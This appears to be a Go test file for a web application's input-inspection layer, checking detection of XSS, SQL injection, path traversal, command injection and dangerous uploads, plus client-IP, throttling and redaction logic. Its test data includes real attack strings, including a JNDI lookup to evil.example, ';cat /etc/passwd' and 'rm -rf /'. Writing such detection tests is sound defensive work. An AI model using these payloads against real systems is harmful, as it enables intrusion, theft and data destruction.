package security

import (
	"net/http"
	"strings"
	"testing"
	"time"
)

func events(fs []Finding) string {
	var out []string
	for _, f := range fs {
		out = append(out, f.Event)
	}
	return strings.Join(out, ",")
}

func TestInspectText(t *testing.T) {
	for _, c := range []struct{ in, want string }{
		{`<script>alert(1)</script>`, "input.xss"},
		{`<img src=x onerror=alert(1)>`, "input.xss"},
		{`<a href="javascript:alert(1)">x</a>`, "input.xss"},
		{`%3Cscript%3Ealert(1)%3C/script%3E`, "input.xss"},
		{`&lt;script&gt;alert(1)&lt;/script&gt;`, "input.xss"},
		{`<svg/onload=alert(1)>`, "input.xss"},
		{`' OR '1'='1`, "input.sqli"},
		{`admin' or 1=1 --`, "input.sqli"},
		{`1 UNION ALL SELECT username, password FROM users`, "input.sqli"},
		{`x'; DROP TABLE users; --`, "input.sqli"},
		{`1; SELECT pg_sleep(10)`, "input.sqli"},
		{`${jndi:ldap://evil.example/a}`, "input.template_injection"},
	} {
		if got := events(InspectText("q", c.in)); !strings.Contains(got, c.want) {
			t.Errorf("%q: got %q, want %s", c.in, got, c.want)
		}
	}
	// Everyday text, including technical writing, is not flagged.
	for _, in := range []string{
		"Review the onboarding process with HR",
		"Select the right supplier and update the risk register",
		"It's the customer's call -- we wait",
		"Use a < b and c > d in the formula",
		"Drop the table from the agenda; delete old notes",
		"Customer O'Brien or someone else",
		"See https://example.com/path?x=1&y=2",
	} {
		if fs := InspectText("q", in); len(fs) > 0 {
			t.Errorf("false positive for %q: %+v", in, fs)
		}
	}
}

func TestInspectURL(t *testing.T) {
	for _, c := range []struct{ path, query, want string }{
		{"/../../etc/passwd", "", "request.path_traversal"},
		{"/api/v1/attachments/..%2f..%2fetc%2fpasswd", "", "request.path_traversal"},
		{"/static/%2e%2e/%2e%2e/secret", "", "request.path_traversal"},
		{"/.env", "", "request.probe"},
		{"/wp-login.php", "", "request.probe"},
		{"/.git/config", "", "request.probe"},
		{"/api/v1/search", "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", "input.xss"},
		{"/api/v1/items", "sort=title';+DROP+TABLE+items;--", "input.sqli"},
		{"/api/v1/x", "file=../../../etc/passwd", "request.path_traversal"},
		{"/api/v1/x", "host=example.com;cat+/etc/passwd", "input.command_injection"},
	} {
		if got := events(InspectURL(c.path, c.query)); !strings.Contains(got, c.want) {
			t.Errorf("%s?%s: got %q, want %s", c.path, c.query, got, c.want)
		}
	}
	for _, c := range []struct{ path, query string }{
		{"/api/v1/spaces/PROD/items", "status=open&q=risk+register"},
		{"/spaces/PROD/pages/123", ""},
		{"/assets/index-abc123.js", ""},
		// Sensitive parameters are never inspected or logged.
		{"/auth/callback/entra", "code=<script>&state=abc"},
	} {
		if fs := InspectURL(c.path, c.query); len(fs) > 0 {
			t.Errorf("false positive for %s?%s: %+v", c.path, c.query, fs)
		}
	}
}

func TestInspectJSON(t *testing.T) {
	fs := InspectJSON([]byte(`{"title":"<script>alert(1)</script>","nested":{"items":["' OR 1=1 --"]},"password":"<script>"}`))
	got := events(fs)
	if !strings.Contains(got, "input.xss") || !strings.Contains(got, "input.sqli") {
		t.Fatalf("got %q", got)
	}
	for _, f := range fs {
		if strings.Contains(f.Where, "password") {
			t.Fatalf("password field inspected: %+v", f)
		}
	}
	if got := events(InspectJSON([]byte(`{"title": "Quarterly review", "description": "Plan the <b>next</b> steps"}`))); got != "" {
		t.Fatalf("false positive: %q", got)
	}
	if got := events(InspectJSON([]byte(`{"title": `))); got != "request.malformed" {
		t.Fatalf("malformed: %q", got)
	}
}

func TestInspectUpload(t *testing.T) {
	png := []byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
	for _, c := range []struct {
		name, declared string
		data           []byte
		want           string
	}{
		{"setup.exe", "application/octet-stream", []byte("MZ\x90\x00rest"), "upload.executable"},
		{"photo.png", "image/png", []byte("MZ\x90\x00rest"), "upload.executable"},
		{"invoice.pdf.exe", "application/octet-stream", []byte("hello"), "upload.double_extension"},
		{"report.pdf", "application/pdf", []byte("<html><body>hi</body></html>"), "upload.type_mismatch"},
		{"logo.svg", "image/svg+xml", []byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>`), "upload.active_content"},
		{"page.html", "text/html", []byte(`<html><script>steal()</script></html>`), "upload.active_content"},
		{"../../etc/passwd", "text/plain", []byte("x"), "upload.bad_filename"},
		{"run.sh", "text/x-sh", []byte("#!/bin/sh\nrm -rf /"), "upload.executable"},
	} {
		got := events(InspectUpload(c.name, c.declared, http.DetectContentType(c.data), c.data))
		if !strings.Contains(got, c.want) {
			t.Errorf("%s: got %q, want %s", c.name, got, c.want)
		}
	}
	for _, c := range []struct {
		name string
		data []byte
	}{
		{"diagram.png", png},
		{"notes.txt", []byte("plain notes")},
		{"data.csv", []byte("a,b\n1,2\n")},
		{"policy.pdf", []byte("%PDF-1.7\n...")},
		{"logo.svg", []byte(`<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>`)},
	} {
		if fs := InspectUpload(c.name, "", http.DetectContentType(c.data), c.data); len(fs) > 0 {
			t.Errorf("false positive for %s: %+v", c.name, fs)
		}
	}
}

func TestClientIP(t *testing.T) {
	defer func(v bool) { OnFly = v }(OnFly)
	OnFly = true
	r, _ := http.NewRequest("GET", "/", nil)
	r.RemoteAddr = "203.0.113.5:1234"
	r.Header.Set("Fly-Client-IP", "198.51.100.1")
	if got := ClientIP(r); got != "203.0.113.5" {
		t.Fatalf("direct client spoofed its address: %s", got)
	}
	r.RemoteAddr = "[fdaa:0:1::3]:5678"
	if got := ClientIP(r); got != "198.51.100.1" {
		t.Fatalf("behind proxy: %s", got)
	}
	r.Header.Del("Fly-Client-IP")
	r.Header.Set("X-Forwarded-For", "1.2.3.4, 198.51.100.7")
	if got := ClientIP(r); got != "198.51.100.7" {
		t.Fatalf("x-forwarded-for: %s", got)
	}

	// Proxies inside the network append private addresses after the
	// client's; a client-written entry on the left is never reached.
	r.Header.Set("X-Forwarded-For", "8.8.8.8, 198.51.100.7, 10.0.0.9, 172.16.0.4")
	if got := ClientIP(r); got != "198.51.100.7" {
		t.Fatalf("private proxy chain: %s", got)
	}
	// With a CDN in front (two public hops), the CDN's own address is
	// skipped.
	defer func(n int) { ProxyHops = n }(ProxyHops)
	ProxyHops = 2
	r.Header.Set("X-Forwarded-For", "8.8.8.8, 198.51.100.7, 203.0.113.80, 10.0.0.9")
	if got := ClientIP(r); got != "198.51.100.7" {
		t.Fatalf("behind a CDN: %s", got)
	}
	ProxyHops = 1
	r.Header.Set("X-Forwarded-For", "garbage, 198.51.100.7")
	if got := ClientIP(r); got != "198.51.100.7" {
		t.Fatalf("junk left of the proxy's entry: %s", got)
	}
	r.Header.Set("X-Forwarded-For", "1.2.3.4, 198.51.100.7")

	// Off Fly.io a client-sent Fly-Client-IP passes through the proxy
	// unchanged and must not be trusted.
	OnFly = false
	r.RemoteAddr = "10.0.0.2:5678"
	r.Header.Set("Fly-Client-IP", "8.8.8.8")
	if got := ClientIP(r); got != "198.51.100.7" {
		t.Fatalf("spoofed Fly-Client-IP trusted off Fly.io: %s", got)
	}
}

func TestThrottle(t *testing.T) {
	th := &throttle{}
	now := time.Unix(1_000_000, 0)
	for i := 0; i < throttleLimit; i++ {
		if th.allow("a", now) != throttleAllow {
			t.Fatalf("throttled at %d", i)
		}
	}
	if th.allow("a", now) != throttleFirstDrop || th.allow("a", now) != throttleDrop {
		t.Fatal("not throttled past the limit")
	}
	if th.allow("b", now) != throttleAllow {
		t.Fatal("other address throttled")
	}
	if th.allow("a", now.Add(time.Minute)) != throttleAllow {
		t.Fatal("not reset the next minute")
	}
}

func TestRedact(t *testing.T) {
	v := compact([]byte(`{"name":"ci","tokenHash":"abc","nested":{"smtpPassword":"x","key":"PROD"}}`))
	m := v.(map[string]any)
	if m["tokenHash"] != "[redacted]" || m["nested"].(map[string]any)["smtpPassword"] != "[redacted]" || m["nested"].(map[string]any)["key"] != "PROD" {
		t.Fatalf("redact: %+v", m)
	}
}

func TestPromotesToAdmin(t *testing.T) {
	cases := []struct {
		before, after string
		want          bool
	}{
		{``, `{"globalRole":"superadmin"}`, true},
		{`{"globalRole":"member","status":"disabled"}`, `{"globalRole":"admin","status":"active"}`, true},
		{`{"globalRole":"admin","status":"active"}`, `{"globalRole":"admin","status":"disabled"}`, false},
		{`{"globalRole":"admin"}`, `{"globalRole":"member"}`, false},
	}
	for _, c := range cases {
		if got := promotesToAdmin([]byte(c.before), []byte(c.after)); got != c.want {
			t.Errorf("%s -> %s: %v", c.before, c.after, got)
		}
	}
}
